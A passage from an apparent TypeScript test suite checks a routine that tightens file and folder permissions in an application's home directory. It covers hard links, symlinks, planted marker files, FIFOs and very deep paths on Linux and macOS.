    expect(control.refusedDirectoryFlags! & fs.constants.O_NOFOLLOW).toBe(fs.constants.O_NOFOLLOW);
  });

  it('uses the account roots on a filesystem that records no owner as they are, at boot and when one is made', () => {
    const existing = folder(path.join(home, 'accounts', 'a'), 0o755);
    control.ownershipNotRecorded = true;

    expect(() => pinAccountRoots(home, LINUX)).not.toThrow();
    expect(() => createPrivateAccountRoot(home, 'b')).not.toThrow();

    expect(modeOf(existing)).toBe(0o755);
    expect(fs.statSync(path.join(home, 'accounts', 'b')).isDirectory()).toBe(true);
    expect(warnings('private_files_could_not_pin_account_root')).toHaveLength(0);
    expect(warnings(KEEPS_NO_MODES).length).toBeGreaterThan(0);
  });

  it('leaves a queued directory with a changed identity for the next launch', async () => {
    const child = folder(path.join(home, 'files'), 0o700);
    const file = write(path.join(child, 'sample.txt'), 0o644);
    control.changedDirectoryIdentity = child;

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete' });
    expect(modeOf(file)).toBe(0o644);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);

    control.changedDirectoryIdentity = null;
    expect((await tightenHomeOnce(home, LINUX)).kind).toBe('tightened');
    expect(modeOf(file)).toBe(0o600);
  });

  it('turns 644 into 600, 755 into 700 and 666 into 600, folders included', async () => {
    const db = write(path.join(home, 'cowork.db'), 0o644);
    const tool = write(path.join(home, 'tools', 'bin', 'run'), 0o755);
    const shared = write(path.join(home, 'files', 'a.txt'), 0o666);
    const projects = folder(path.join(home, 'projects'), 0o755);
    fs.chmodSync(path.join(home, 'tools'), 0o775);

    const result = await tightenHomeOnce(home, LINUX);

    expect(result).toEqual({ kind: 'tightened', changed: 7, skipped: 0 });
    expect(modeOf(db)).toBe(0o600);
    expect(modeOf(tool)).toBe(0o700);
    expect(modeOf(shared)).toBe(0o600);
    expect(modeOf(projects)).toBe(0o700);
    expect(modeOf(path.join(home, 'tools'))).toBe(0o700);
    expect(modeOf(path.join(home, 'tools', 'bin'))).toBe(0o700);
    expect(modeOf(path.join(home, 'files'))).toBe(0o700);
  });

  it('never changes the owner bits', async () => {
    const readOnly = write(path.join(home, 'read-only'), 0o444);
    await tightenHomeOnce(home, LINUX);
    expect(modeOf(readOnly)).toBe(0o400);
  });

  /* A FIFO cannot be opened without blocking on a writer, and a file without
   * its owner's read bit cannot be opened at all: both are changed through the
   * volume file ID on macOS and an O_PATH descriptor on Linux. */
  it('tightens a FIFO and a file its owner cannot read', async () => {
    const fifo = path.join(home, 'events.fifo');
    expect(spawnSync('mkfifo', ['-m', '644', fifo]).status).toBe(0);
    const writeOnly = write(path.join(home, 'drop-box'), 0o244);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 2, skipped: 0 });

    expect(fs.lstatSync(fifo).isFIFO()).toBe(true);
    expect(modeOf(fifo)).toBe(0o600);
    expect(modeOf(writeOnly)).toBe(0o200);
  });

  it('does not follow a link: the target outside the home keeps its mode and ctime', async () => {
    const outsideDir = folder(path.join(root, 'outside'), 0o755);
    const outsideFile = write(path.join(outsideDir, 'notes.txt'), 0o644);
    fs.symlinkSync(outsideFile, path.join(home, 'link-to-file'));
    fs.symlinkSync(outsideDir, path.join(home, 'link-to-folder'));
    const before = [fs.statSync(outsideFile), fs.statSync(outsideDir)].map((s) => [s.mode, s.ctimeMs]);

    await tightenHomeOnce(home, LINUX);

    const after = [fs.statSync(outsideFile), fs.statSync(outsideDir)].map((s) => [s.mode, s.ctimeMs]);
    expect(after).toEqual(before);
  });

  function hardLink(outsideMode: number, inside: string): { outside: string; inside: string } {
    const outside = write(path.join(root, 'cache', path.basename(inside)), outsideMode);
    fs.mkdirSync(path.dirname(inside), { recursive: true });
    fs.linkSync(outside, inside);
    return { outside, inside };
  }

  it.each([
    ['there is no hard-link setting, as on macOS', null],
    ['Linux hard links are unprotected', '0'],
  ])('gives a hard-linked file its own private inode when %s, so the name outside the home keeps its mode and sees nothing the user writes', async (_case, setting) => {
    control.protectedHardlinks = setting;
    const db = hardLink(0o644, path.join(home, 'cowork.db'));
    fs.writeFileSync(db.outside, 'rows');

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });

    expect([modeOf(db.inside), fs.lstatSync(db.inside).nlink, fs.readFileSync(db.inside, 'utf8')]).toEqual([0o600, 1, 'rows']);
    expect([modeOf(db.outside), fs.lstatSync(db.outside).nlink]).toEqual([0o644, 1]);
    fs.writeFileSync(db.inside, 'new rows');
    expect(fs.readFileSync(db.outside, 'utf8')).toBe('rows');
  });

  /* The pass copies on the main process's event loop, so it reads the file
   * through a descriptor it checks against what lstat saw, and a swap in
   * between, such as the sidecar's own temp-and-rename write, stops it. */
  it('refuses to copy a hard-linked file swapped between its lstat and its open, and leaves no temp file', async () => {
    const db = hardLink(0o644, path.join(home, 'cowork.db'));
    control.replaceBeforeOpen = { entry: db.inside, by: 'file' };

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete', failure: { kind: 'entry', entry: db.inside } });

    expect(fs.readdirSync(home).filter((name) => name.endsWith('.tmp'))).toEqual([]);
    expect(fs.readFileSync(db.inside, 'utf8')).toBe('replaced');
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
  });

  it('removes its temp copy when the rename over the name fails, and leaves both names on the file', async () => {
    const db = hardLink(0o644, path.join(home, 'cowork.db'));
    vi.spyOn(fs.promises, 'rename').mockRejectedValueOnce(Object.assign(new Error('EBUSY: resource busy or locked, rename'), { code: 'EBUSY' }));

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete' });

    expect(fs.readdirSync(home).filter((name) => name.endsWith('.tmp'))).toEqual([]);
    expect(fs.lstatSync(db.inside).nlink).toBe(2);
  });

  /* Ubuntu's umask of 002 makes uv's cache files 0664, and a staging build's
   * uv/tools holds hard links to them. Ubuntu's user-private group has only
   * the user in it, so the tool environment is kept and tightened, and the
   * cache, a name outside the home, keeps its mode. */
  it('never changes a mode at a name outside the home, as the 0664 cache file a kept tool environment shares, when Linux protects hard links or not', async () => {
    const user = os.userInfo().username;
    const sitePackages = path.join(home, 'uv', 'tools', 'cowork-server', 'lib', 'python3.13', 'site-packages');
    const pkg = hardLink(0o664, path.join(sitePackages, 'cowork_server', '__init__.py'));
    const gid = fs.statSync(pkg.inside).gid;
    execFile.mockImplementation((cmd: string, args: string[], _opts: unknown, cb: (err: Error | null, stdout?: string) => void) => {
      if (!cmd.endsWith('/getent')) return cb(new Error(`not found: ${cmd}`));
      return cb(null, args[0] === 'group' ? `${user}:x:${gid}:\n` : `${user}:x:${process.getuid!()}:${gid}::/home/${user}:/bin/sh\n`);
    });
    for (const setting of ['1', '0']) {
      fs.rmSync(path.join(home, PRIVATE_MODES_MARKER), { force: true });
      control.protectedHardlinks = setting;

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

      expect([modeOf(pkg.outside), fs.lstatSync(pkg.outside).nlink]).toEqual([0o664, 1]);
      expect([modeOf(pkg.inside), fs.lstatSync(pkg.inside).nlink]).toEqual([0o600, 1]);
      fs.rmSync(pkg.inside);
      fs.linkSync(pkg.outside, pkg.inside);
    }
  });

  /* Neither has bytes the pass can copy into a file of its own, and a chmod
   * would change the mode at the name outside the home. Both are left with
   * the warning for entries left as they are, and the marker is recorded, so
   * the pass doesn't run again at every launch. */
  it.each([
    ['a FIFO', (outside: string) => {
      expect(spawnSync('mkfifo', ['-m', '644', outside]).status).toBe(0);
    }, 0o644],
    ['a file its owner can’t read', (outside: string) => {
      write(outside, 0o244);
    }, 0o244],
  ])('leaves %s with a second name outside the home as it is, so that name keeps its mode', async (_case, make, outsideMode) => {
    const outside = path.join(folder(path.join(root, 'outside'), 0o755), 'shared');
    make(outside);
    const inside = path.join(folder(path.join(home, 'projects'), 0o755), 'shared');
    fs.linkSync(outside, inside);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 1 });

    expect([modeOf(outside), fs.lstatSync(outside).nlink, fs.lstatSync(inside).ino]).toEqual([outsideMode, 2, fs.lstatSync(outside).ino]);
    expect(warnings('private_files_left_some_entries_in_a_home_as_they_are')).toHaveLength(1);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  it('leaves a package file uv hard-linked from its cache where Linux protects hard links, so the cache keeps its mode', async () => {
    control.protectedHardlinks = '1\n';
    const sitePackages = path.join(home, 'uv', 'tools', 'cowork-server', 'lib', 'python3.13', 'site-packages');
    const pkg = hardLink(0o644, path.join(sitePackages, '__init__.py'));
    const db = write(path.join(home, 'cowork.db'), 0o644);

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect(modeOf(pkg.outside)).toBe(0o644);
    expect(modeOf(pkg.inside)).toBe(0o644);
    expect(modeOf(sitePackages)).toBe(0o700);
    expect(modeOf(db)).toBe(0o600);
  });

  it('still gives its own inode to a hard-linked file that grants group or other write, which protected hard links let another account link, and changes no mode at its other name', async () => {
    control.protectedHardlinks = '1';
    const shared = hardLink(0o666, path.join(home, 'files', 'shared.txt'));

    await tightenHomeOnce(home, LINUX);

    expect([modeOf(shared.inside), fs.lstatSync(shared.inside).nlink]).toEqual([0o600, 1]);
    expect(modeOf(shared.outside)).toBe(0o666);
  });

  it('keeps the owner’s bits, and only those, on the inode it gives a hard-linked executable or read-only file', async () => {
    const tool = hardLink(0o755, path.join(home, 'bin', 'run'));
    const readOnly = hardLink(0o444, path.join(home, 'files', 'read-only.txt'));

    await tightenHomeOnce(home, LINUX);

    expect([modeOf(tool.inside), modeOf(readOnly.inside)]).toEqual([0o700, 0o400]);
    expect([modeOf(tool.outside), modeOf(readOnly.outside)]).toEqual([0o755, 0o444]);
  });

  it('pins coding/ under every store root and leaves the modes of the copies inside', async () => {
    const roots = [home, path.join(home, 'accounts', 'b'), path.join(home, 'accounts', 'b', 'orgs', 'o'), path.join(home, 'orgs', 'o')];
    const copies = roots.map((storeRoot) => {
      folder(path.join(storeRoot, 'coding'), 0o755);
      return {
        file: write(path.join(storeRoot, 'coding', 'task', 'repo', 'main.py'), 0o644),
        script: write(path.join(storeRoot, 'coding', 'task', 'repo', 'run.sh'), 0o755),
        dir: folder(path.join(storeRoot, 'coding', 'task', 'repo'), 0o755),
      };
    });

    await tightenHomeOnce(home, LINUX);

    for (const storeRoot of roots) expect(modeOf(path.join(storeRoot, 'coding'))).toBe(0o700);
    for (const copy of copies) {
      expect(modeOf(copy.file)).toBe(0o644);
      expect(modeOf(copy.script)).toBe(0o755);
      expect(modeOf(copy.dir)).toBe(0o755);
    }
  });

  it('does not enter coding/ even to cut hard links', async () => {
    const session = folder(path.join(home, 'coding', 'sessions', 's1'), 0o755);
    const events = hardLink(0o644, path.join(session, 'events.jsonl'));
    const copy = write(path.join(home, 'coding', 'task', 'main.py'), 0o644);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });

    expect([modeOf(events.inside), fs.lstatSync(events.inside).nlink]).toEqual([0o644, 2]);
    expect(modeOf(events.outside)).toBe(0o644);
    expect(modeOf(copy)).toBe(0o644);
    expect(modeOf(session)).toBe(0o755);
    expect(modeOf(path.join(home, 'coding'))).toBe(0o700);
  });

  it('leaves a hard link under coding/ that only the user can have made, where Linux protects hard links', async () => {
    control.protectedHardlinks = '1';
    const pkg = hardLink(0o644, path.join(home, 'coding', 'task', '.venv', 'site.py'));

    await tightenHomeOnce(home, LINUX);

    expect(modeOf(pkg.inside)).toBe(0o644);
  });

  it('preserves checkouts under a managed project, while protecting their container and sibling config', async () => {
    const mindshub = path.join(home, 'projects', 'example', '.claude-mindshub');
    const tasks = folder(path.join(mindshub, 'tasks'), 0o755);
    const tool = write(path.join(tasks, 'task', 'build.sh'), 0o755);
    const readme = write(path.join(tasks, 'task', 'README'), 0o644);
    const config = write(path.join(mindshub, 'config', 'settings.json'), 0o644);

    expect((await tightenHomeOnce(home, LINUX)).kind).toBe('tightened');

    expect(modeOf(tasks)).toBe(0o700);
    expect([modeOf(tool), modeOf(readme), modeOf(config)]).toEqual([0o755, 0o644, 0o600]);
  });

  it('enters a folder named coding that is not under a store root', async () => {
    const nested = write(path.join(home, 'projects', 'p', 'coding', 'notes.md'), 0o644);
    await tightenHomeOnce(home, LINUX);
    expect(modeOf(nested)).toBe(0o600);
  });

  it('writes a 0600 marker after a complete pass and does nothing on the next run', async () => {
    write(path.join(home, 'cowork.db'), 0o644);

    await tightenHomeOnce(home, LINUX);
    const loosened = write(path.join(home, 'later.json'), 0o644);
    const second = await tightenHomeOnce(home, LINUX);

    expect(modeOf(path.join(home, PRIVATE_MODES_MARKER))).toBe(0o600);
    expect(second).toEqual({ kind: 'already-tightened' });
    expect(modeOf(loosened)).toBe(0o644);
  });

  it('records the marker when a folder of the user holds its name, and does nothing on the next run', async () => {
    const theirs = folder(path.join(home, PRIVATE_MODES_MARKER), 0o755);
    write(path.join(home, 'cowork.db'), 0o644);

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });

    expect(fs.statSync(theirs).isDirectory()).toBe(true);
    expect(modeOf(theirs)).toBe(0o700);
  });

  /* An older build could leave a home writable by another account, as a
   * group-shared umask of 002 does. */
  it('does not count a marker another account planted: the pass runs, refuses the home by that name, and records no marker until it is gone', async () => {
    const planted = write(path.join(home, PRIVATE_MODES_MARKER), 0o666, 'planted');
    const database = write(path.join(home, 'cowork.db'), 0o644);
    control.ownedByAnotherAccount = new Set([planted]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([planted]));
    expect(modeOf(database)).toBe(0o600);
    expect([fs.readFileSync(planted, 'utf8'), modeOf(planted)]).toEqual(['planted', 0o666]);
    expect(fs.existsSync(path.join(home, `${PRIVATE_MODES_MARKER}.done`))).toBe(false);

    fs.rmSync(planted);
    control.ownedByAnotherAccount = new Set();
    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });
    expect(modeOf(path.join(home, PRIVATE_MODES_MARKER))).toBe(0o600);
  });

  /* A marker counts only when the user owns it, as in anton and
   * cowork-server: root's file at the marker's name, as a sudo run could
   * leave one, is taken as the user's entry but never as the marker. */
  it('does not count a marker root owns: the pass runs, and records its own under the second name', async () => {
    const roots = write(path.join(home, PRIVATE_MODES_MARKER), 0o644, MARKER_BODY);
    const database = write(path.join(home, 'cowork.db'), 0o644);
    control.ownedByRoot = new Set([roots]);

    expect(await homePassIsDone(home, LINUX)).toBe(false);
    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect(modeOf(database)).toBe(0o600);
    expect(fs.readFileSync(path.join(home, `${PRIVATE_MODES_MARKER}.done`), 'utf8')).toContain('tightenedAt');
    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });
  });

  it('does not count a second name of one of the user’s files at the marker’s name', async () => {
    const elsewhere = write(path.join(root, 'notes.md'), 0o600, MARKER_BODY);
    fs.linkSync(elsewhere, path.join(home, PRIVATE_MODES_MARKER));
    const database = write(path.join(home, 'cowork.db'), 0o644);

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });

    expect(modeOf(database)).toBe(0o600);
    expect(fs.readFileSync(elsewhere, 'utf8')).toBe(MARKER_BODY);
    expect(fs.statSync(path.join(home, PRIVATE_MODES_MARKER)).ino).not.toBe(fs.statSync(elsewhere).ino);
  });

  it.each([PRIVATE_MODES_MARKER, `${PRIVATE_MODES_MARKER}.done`])('never promotes a shared %s during a failed walk', async (name) => {
    const outside = write(path.join(root, 'outside'), 0o664, MARKER_BODY);
    fs.linkSync(outside, path.join(home, name));
    const other = name === PRIVATE_MODES_MARKER ? `${PRIVATE_MODES_MARKER}.done` : PRIVATE_MODES_MARKER;
    const unrelated = write(path.join(home, other), 0o600, 'keep this');
    const theirs = write(path.join(home, 'theirs'), 0o644);
    control.ownedByAnotherAccount.add(theirs);
    for (let launch = 0; launch < 2; launch++) {
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'refused', entry: theirs });
      expect(await homePassIsDone(home, LINUX)).toBe(false);
    }
    expect(fs.readFileSync(unrelated, 'utf8')).toBe('keep this');
    expect([modeOf(outside), fs.readFileSync(outside, 'utf8')]).toEqual([0o664, MARKER_BODY]);
  });

  /* In a home an older build left group-writable, another account can rename
   * a file of the user's it doesn't need, such as a log, to the marker's name:
   * a rename needs only write access to the folder. The pass must still run,
   * or the hard link that account holds to the user's 0664 .env keeps reading
   * it. The file is the user's and has one name; its group bits give it away,
   * as its body would. */
  it('does not count one of the user’s group-writable files renamed to the marker’s name, and cuts the hard link the pass is for', async () => {
    const env = write(path.join(home, '.env'), 0o664, 'KEY=secret');
    const theirLink = path.join(root, 'their-link');
    fs.linkSync(env, theirLink);
    const log = write(path.join(home, 'old.log'), 0o664, MARKER_BODY);
    fs.renameSync(log, path.join(home, PRIVATE_MODES_MARKER));

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    // The user's .env has its own inode now, and the other name keeps the old one.
    expect([modeOf(env), fs.lstatSync(env).nlink, modeOf(theirLink)]).toEqual([0o600, 1, 0o664]);
    // Only the completed pass may publish a fresh marker.
    expect(modeOf(path.join(home, PRIVATE_MODES_MARKER))).toBe(0o600);
    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });
  });

  /* Another account can't write into a 0600 file of the user's, so a renamed
   * one keeps a body that is no marker's. */
  it('does not count a 0600 file of the user’s at the marker’s name that holds no marker body', async () => {
    const env = write(path.join(home, '.env'), 0o664, 'KEY=secret');
    const theirLink = path.join(root, 'their-link');
    fs.linkSync(env, theirLink);
    const log = write(path.join(home, 'old.log'), 0o600, 'a log line\n');
    fs.renameSync(log, path.join(home, PRIVATE_MODES_MARKER));

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });

    expect([modeOf(env), fs.lstatSync(env).nlink, modeOf(theirLink)]).toEqual([0o600, 1, 0o664]);
    expect(fs.existsSync(path.join(home, `${PRIVATE_MODES_MARKER}.done`))).toBe(true);
  });

  /* exFAT or FAT on macOS, WSL's /mnt/c and vfat with fmask 0022 report group
   * or other bits on every file, the pass's own new 0600 marker included.
   * Modes decide nothing there, so the marker counts without them. */
  it('counts its marker on a filesystem that keeps no modes, so the pass runs once, and leaves no probe behind', async () => {
    write(path.join(home, 'cowork.db'), 0o644);
    control.widenModes = true;

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });
    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });

    expect(fs.readdirSync(home).filter((name) => name.startsWith('.cowork-mode-probe-'))).toEqual([]);
    expect(warnings('private_files_could_not_tighten_every_entry_in_a_home')).toEqual([]);
  });

  it('refuses the home, naming another account’s files at every marker name, and records no marker', async () => {
    const planted = [
      write(path.join(home, PRIVATE_MODES_MARKER), 0o666, 'planted'),
      write(path.join(home, `${PRIVATE_MODES_MARKER}.done`), 0o666, 'planted'),
    ];
    control.ownedByAnotherAccount = new Set(planted);

    const result = await tightenHomeOnce(home, LINUX);

    expect(result).toMatchObject({ kind: 'refused', refusal: 'another-owner-in-home', named: { count: 2 } });
    expect(result.kind === 'refused' && [...(result.named?.entries ?? [])].sort()).toEqual([...planted].sort());
    expect(planted.map((entry) => fs.readFileSync(entry, 'utf8'))).toEqual(['planted', 'planted']);
  });

  it('records no marker, and runs again, when the user’s own folders hold every marker name', async () => {
    folder(path.join(home, PRIVATE_MODES_MARKER), 0o755);
    folder(path.join(home, `${PRIVATE_MODES_MARKER}.done`), 0o755);

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete', failure: { kind: 'marker' } });
    expect(warnings('private_files_could_not_tighten_every_entry_in_a_home')).toHaveLength(1);
    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'incomplete' });
  });

  it('logs a warning and writes no marker when a chmod fails, then retries next launch', async () => {
    const stuck = write(path.join(home, 'stuck.db'), 0o644);
    const other = write(path.join(home, 'other.db'), 0o644);
    control.failChmodFor = { entry: stuck, code: 'EIO' };

    const result = await tightenHomeOnce(home, LINUX);

    expect(result).toEqual({ kind: 'incomplete', changed: 1, failures: 1, failure: { kind: 'entry', entry: stuck, code: 'EIO' } });
    expect(modeOf(other)).toBe(0o600);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
    expect(warnings('private_files_could_not_tighten_every_entry_in_a_home')).toHaveLength(1);

    control.failChmodFor = null;
    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });
    expect(modeOf(stuck)).toBe(0o600);
  });

  it.each(['EPERM', 'ENOTSUP'])('counts an entry whose chmod fails with %s as left for good, warns once with the count, and records the marker', async (code) => {
    const locked = write(path.join(home, 'locked.db'), 0o644);
    const other = write(path.join(home, 'other.db'), 0o644);
    control.failChmodFor = { entry: locked, code };

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 1 });

    expect(modeOf(other)).toBe(0o600);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
    const skipped = warnings('private_files_left_some_entries_in_a_home_as_they_are');
    expect(skipped).toHaveLength(1);
    expect(skipped[0]).toContainEqual({ count: 1 });
    expect(warnings('private_files_could_not_tighten_every_entry_in_a_home')).toHaveLength(0);
  });

  // Root can list and search a folder without its owner's bits for that.
  it.skipIf(process.getuid?.() === 0)('leaves a folder its owner cannot list or search for good, and records the marker', async () => {
    const unlisted = folder(path.join(home, 'unlisted'), 0o755);
    const unsearched = folder(path.join(home, 'unsearched'), 0o755);
    const below = [write(path.join(unlisted, 'notes.md'), 0o644), write(path.join(unsearched, 'notes.md'), 0o644)];
    fs.chmodSync(unlisted, 0o355);
    fs.chmodSync(unsearched, 0o655);
    try {
      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 2, skipped: 2 });
      expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
      // Their own modes lost the group and other bits, which shuts everyone else out of what is below.
      expect([modeOf(unlisted), modeOf(unsearched)]).toEqual([0o300, 0o600]);
    } finally {
      fs.chmodSync(unlisted, 0o700);
      fs.chmodSync(unsearched, 0o700);
    }
    expect(below.map(modeOf)).toEqual([0o644, 0o644]);
  });

  it('leaves a folder whose open is denied for good, and records the marker', async () => {
    const denied = folder(path.join(home, 'denied'), 0o700);
    write(path.join(denied, 'notes.md'), 0o644);
    control.openDenied = new Set([denied]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  /* Node has no openat, so on macOS the pass reaches a child through its
   * folder's `/.vol/<dev>/<ino>/<name>`. Before macOS 27 the kernel turns that
   * into the folder's real path plus the name, and cuts a result of exactly
   * 1,024 bytes short by its last byte (xnu's vfs_getrealpath), which reaches
   * another entry, or none. So one folder here has a real path of exactly
   * 1,024 bytes. Where the kernel can't reach it, the pass names it, writes no
   * marker, and runs again next launch. macOS 27 reaches it and everything
   * below it, as Linux's `/proc/self/fd/<fd>/<name>` does. */
  it('walks a home deeper than PATH_MAX, opening each folder from its parent', async () => {
    const name = 'd'.repeat(200);
    const step = name.length + 1;
    const depth = 25; // 5,000 bytes of path: past PATH_MAX on Linux (4,096) and macOS (1,024)
    // A first folder whose name puts one folder below it at exactly 1,024 bytes.
    const first = 'p'.repeat((1023 - Buffer.byteLength(home)) % step || step);
    const below = (levels: number) => path.join(home, first, ...Array<string>(levels).fill(name));
    // `cd -P`: dash, the sh of Debian and Ubuntu, joins a logical cd into one path and fails past PATH_MAX.
    const made = spawnSync('sh', ['-c', `cd "$1" && mkdir -m 755 "$2" && cd -P "$2" && i=0 && while [ $i -lt ${depth} ]; do mkdir -m 755 "$3" && cd -P "$3" || exit 1; i=$((i+1)); done && printf x > deep.txt && chmod 644 deep.txt`, 'sh', home, first, name]);
    expect(made.status).toBe(0);
    try {
      // `first` and the folders below it whose real path, with its NUL, fits in PATH_MAX on macOS, then the one of 1,024 bytes.
      const reached = (1023 - Buffer.byteLength(home) - first.length) / step;
      const atPathMax = below(reached);
      expect(Buffer.byteLength(atPathMax)).toBe(1024);
      if (process.platform === 'darwin' && !volumeReachesPastPathMax(below(reached - 1))) {
        expect(await tightenHomeOnce(home, LINUX)).toEqual({
          kind: 'incomplete',
          changed: reached,
          failures: 1,
          failure: { kind: 'entry', entry: atPathMax, code: 'ENAMETOOLONG' },
        });
        expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
        return;
      }
      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: depth + 2, skipped: 0 });
      const deepMode = spawnSync('sh', ['-c', `cd "$1" && cd -P "$2" && i=0 && while [ $i -lt ${depth} ]; do cd -P "$3" || exit 1; i=$((i+1)); done && (stat -c %a deep.txt 2>/dev/null || stat -f %Lp deep.txt)`, 'sh', home, first, name], { encoding: 'utf8' });
      expect(deepMode.stdout.trim()).toBe('600');
    } finally {
      spawnSync('rm', ['-rf', path.join(home, first)]);
    }
  });

  /* A home whose real path is 1,004 bytes puts the marker's second name,
   * `.private-modes.done`, at exactly 1,024 bytes. Before macOS 27 the kernel
   * would cut that name's `/.vol` path short, as the tests above say, and read
   * the user's `.private-modes.don` as the marker, so the pass would never
   * run. There a name the kernel would cut short is no marker. On every
   * kernel the pass runs, and records its marker at its first name. */
  it('takes no file one byte short of the marker’s second name for the marker in a home of 1,004 bytes', async () => {
    const { deepHome, top, inHome } = deepHomeOf(1004);
    write(path.join(deepHome, `${PRIVATE_MODES_MARKER}.don`), 0o600, MARKER_BODY);
    const notes = write(path.join(deepHome, 'x'), 0o644);
    try {
      expect(await tightenHomeOnce(deepHome, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });
      expect(modeOf(notes)).toBe(0o600);
      expect(fs.readFileSync(path.join(deepHome, PRIVATE_MODES_MARKER), 'utf8')).toMatch(/^\{"tightenedAt":/);
      expect(await tightenHomeOnce(deepHome, LINUX)).toEqual({ kind: 'already-tightened' });
      expect(inHome('ls -A').split('\n').filter(Boolean).sort()).toEqual([PRIVATE_MODES_MARKER, `${PRIVATE_MODES_MARKER}.don`, 'x']);
    } finally {
      spawnSync('rm', ['-rf', top]);
    }
  });

  /* A home whose real path is 1,009 bytes puts the marker's first name,
   * `.private-modes`, at exactly 1,024 bytes. Before macOS 27 the kernel would
   * cut that name's `/.vol` path short, and the pass would write its marker
   * as `.private-mode`. There it writes no marker, and reports itself
   * incomplete, so it runs again next launch. Elsewhere it records its marker
   * at that name. */
  it('writes no marker under a name the kernel would cut short in a home of 1,009 bytes', async () => {
    const { deepHome, top, inHome } = deepHomeOf(1009);
    const notes = write(path.join(deepHome, 'x'), 0o644);
    try {
      if (process.platform === 'darwin' && !volumeReachesPastPathMax(deepHome)) {
        expect(await tightenHomeOnce(deepHome, LINUX)).toEqual({
          kind: 'incomplete',
          changed: 1,
          failures: 1,
          failure: { kind: 'marker', code: 'ENAMETOOLONG' },
        });
        expect(modeOf(notes)).toBe(0o600);
        expect(inHome('ls -A').split('\n').filter(Boolean)).toEqual(['x']);
        return;
      }
      expect(await tightenHomeOnce(deepHome, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });
      expect(await tightenHomeOnce(deepHome, LINUX)).toEqual({ kind: 'already-tightened' });
      expect(inHome('ls -A').split('\n').filter(Boolean).sort()).toEqual([PRIVATE_MODES_MARKER, 'x']);
    } finally {
      spawnSync('rm', ['-rf', top]);
    }
  });

  /* On a filesystem that keeps no modes, every file reports group or other
   * bits, the marker included, and the marker counts once a probe file the
   * pass makes beside it shows that (`.cowork-mode-probe-<12 hex digits>`). A
   * home whose real path is 992 bytes puts that probe at exactly 1,024 bytes.
   * Older macOS kernels would truncate the `/.vol` lookup. Without file
   * IDs, even newer kernels reject the full path. If the probe cannot run,
   * the pass invalidates the stale marker before walking and reuses the
   * first name on success. Otherwise the probe confirms the original marker. */
  it.each(process.platform === 'darwin' ? [true, false] : [true])('checks the mode probe at the 992-byte home boundary (volume IDs resolve: %s)', async (volumeIdsResolve) => {
    const { deepHome, top, inHome } = deepHomeOf(992);
    const marker = write(path.join(deepHome, PRIVATE_MODES_MARKER), 0o600, MARKER_BODY);
    control.volumeIdsResolve = volumeIdsResolve;
    control.widenModes = true;
    try {
      const probeFits = process.platform !== 'darwin' || (volumeIdsResolve && volumeReachesPastPathMax(deepHome));
      const result = await tightenHomeOnce(deepHome, LINUX);
      expect(result.kind).toBe(probeFits ? 'already-tightened' : 'tightened');
      expect(inHome('ls -A').split('\n').filter(Boolean)).toEqual([PRIVATE_MODES_MARKER]);
      const body = fs.readFileSync(marker, 'utf8');
      if (probeFits) {
        expect(body).toBe(MARKER_BODY);
      } else {
        expect(body).not.toBe(MARKER_BODY);
        expect(JSON.parse(body)).toEqual({ tightenedAt: expect.any(String) });
      }
    } finally {
      spawnSync('rm', ['-rf', top]);
    }
  });

  /* FAT and exFAT resolve no `/.vol/<dev>/<ino>`. The pass, the account roots
